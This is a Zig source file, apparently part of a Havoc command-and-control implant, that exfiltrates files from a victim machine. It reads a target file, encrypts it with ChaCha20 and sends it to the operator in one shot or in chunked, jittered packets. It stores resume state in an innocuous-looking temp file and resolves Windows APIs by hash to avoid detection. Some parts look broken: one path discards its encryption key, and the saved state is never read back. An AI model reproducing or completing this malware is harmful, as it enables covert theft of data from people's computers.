const std = @import("std");
const common = @import("../common.zig");
const defs = @import("../definitions/definitions.zig");
const resolver = @import("../resolver.zig");
const crypto = @import("../storage/crypto.zig");
const havoc = @import("havoc.zig");
const dbg = common.dbg;

pub const CHUNK_HEADER = extern struct {
    file_id: u64,
    chunk_index: u32,
    total_chunks: u32,
    data_size: u32,
    checksum: u32,
    nonce: [12]u8,
};

pub const RESUME_STATE = extern struct {
    magic: u32 = 0x53544154,
    file_path_hash: u64,
    last_offset: u64,
    chunk_index: u32,
    key: [32]u8,
    reserved: [16]u8 = [_]u8{0} ** 16,
};

pub const CHUNK_SIZE = 512 * 1024; // 512KB
pub const EXFIL_THRESHOLD = 5 * 1024 * 1024; // 5MB

pub fn saveState(io: anytype, state: RESUME_STATE) !void {
    const cwd = std.Io.Dir.cwd();
    try cwd.writeFile(io, .{
        .sub_path = "sess_049283.tmp",
        .data = std.mem.asBytes(&state),
    });
}

pub fn deleteState(io: anytype) void {
    const cwd = std.Io.Dir.cwd();
    cwd.deleteFile(io, "sess_049283.tmp") catch {};
}

pub fn startExfiltration(allocator: std.mem.Allocator, io: anytype, file_path: []const u8) !void {
    dbg("Starting exfiltration for: {s}", .{file_path});
    const cwd = std.Io.Dir.cwd();
    const file = try cwd.openFile(io, file_path, .{});
    defer file.close(io);

    const stat = try file.stat(io);

    if (stat.size < EXFIL_THRESHOLD) {
        dbg("File size {d} < threshold. Running QuickShot.", .{stat.size});
        try runQuickShot(allocator, io, file, stat.size);
    } else {
        dbg("File size {d} >= threshold. Running FragmentStream.", .{stat.size});
        try runFragmentStream(allocator, io, file, stat.size, file_path);
    }

    // Cleanup session file on success
    deleteState(io);
    dbg("Exfiltration complete and state cleaned up.", .{});
}

fn runQuickShot(allocator: std.mem.Allocator, io: anytype, file: std.fs.File, size: u64) !void {
    const data = try allocator.alloc(u8, size);
    defer allocator.free(data);

    var reader_buf: [4096]u8 = undefined;
    var reader = file.reader(io, &reader_buf);
    
    const read = try reader.readVec(&.{data});
    if (read != size) return error.IncompleteRead;

    // Encrypt before sending
    var key: [32]u8 = undefined;
    var nonce: [12]u8 = undefined;
    std.crypto.random.bytes(&key);
    std.crypto.random.bytes(&nonce);

    crypto.chacha20_xcrypt(key, nonce, 0, data);

    // Send data via Havoc
    try havoc.reportTaskOutput(allocator, @as(u32, 0x1337), data);
}

fn getTickCount64() u64 {
    const pGetTickCount64: defs.KERNEL32.G_TICK = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_GETTICKCOUNT64) orelse return 0);
    return pGetTickCount64();
}

fn runFragmentStream(allocator: std.mem.Allocator, io: anytype, file: std.fs.File, size: u64, file_path: []const u8) !void {
    // In 0.16.0, DefaultPrng is in std.rand
    var prng = std.rand.DefaultPrng.init(getTickCount64());
    const rand = prng.random();

    const total_chunks = @as(u32, @intCast((size + CHUNK_SIZE - 1) / CHUNK_SIZE));
    var current_offset: u64 = 0;
    var chunk_index: u32 = 0;

    var key: [32]u8 = undefined;
    std.crypto.random.bytes(&key);

    const buffer = try allocator.alloc(u8, CHUNK_SIZE);
    defer allocator.free(buffer);

    while (current_offset < size) {
        const remaining = size - current_offset;
        const current_chunk_size = @min(@as(u64, CHUNK_SIZE), remaining);

        try file.seekTo(io, current_offset);
        
        var reader_buf: [4096]u8 = undefined;
        var reader = file.reader(io, &reader_buf);
        const bytes_read = try reader.readVec(&.{buffer[0..current_chunk_size]});
        if (bytes_read != current_chunk_size) return error.IncompleteRead;

        var nonce: [12]u8 = undefined;
        std.crypto.random.bytes(&nonce);

        // Encrypt chunk
        crypto.chacha20_xcrypt(key, nonce, chunk_index, buffer[0..current_chunk_size]);

        // Construct header
        const header = CHUNK_HEADER{
            .file_id = common.additiveHash(file_path),
            .chunk_index = chunk_index,
            .total_chunks = total_chunks,
            .data_size = @as(u32, @intCast(current_chunk_size)),
            .checksum = crypto.calculateChecksum(buffer[0..current_chunk_size]),
            .nonce = nonce,
        };

        // Combine header and data for sending
        const packet_size = @sizeOf(CHUNK_HEADER) + current_chunk_size;
        const packet = try allocator.alloc(u8, packet_size);
        defer allocator.free(packet);

        @memcpy(packet[0..@sizeOf(CHUNK_HEADER)], std.mem.asBytes(&header));
        @memcpy(packet[@sizeOf(CHUNK_HEADER)..], buffer[0..current_chunk_size]);

        try havoc.reportTaskOutput(allocator, @as(u32, 0x1338), packet);

        current_offset += current_chunk_size;
        chunk_index += 1;

        // Save state for resumption
        try saveState(io, RESUME_STATE{
            .file_path_hash = common.additiveHash(file_path),
            .last_offset = current_offset,
            .chunk_index = chunk_index,
            .key = key,
        });

        // Jitter: sleep between 500ms and 2s
        const jitter_ms = rand.intRangeAtMost(u64, 500, 2000);
        std.time.sleep(jitter_ms * std.time.ns_per_ms);
    }
}

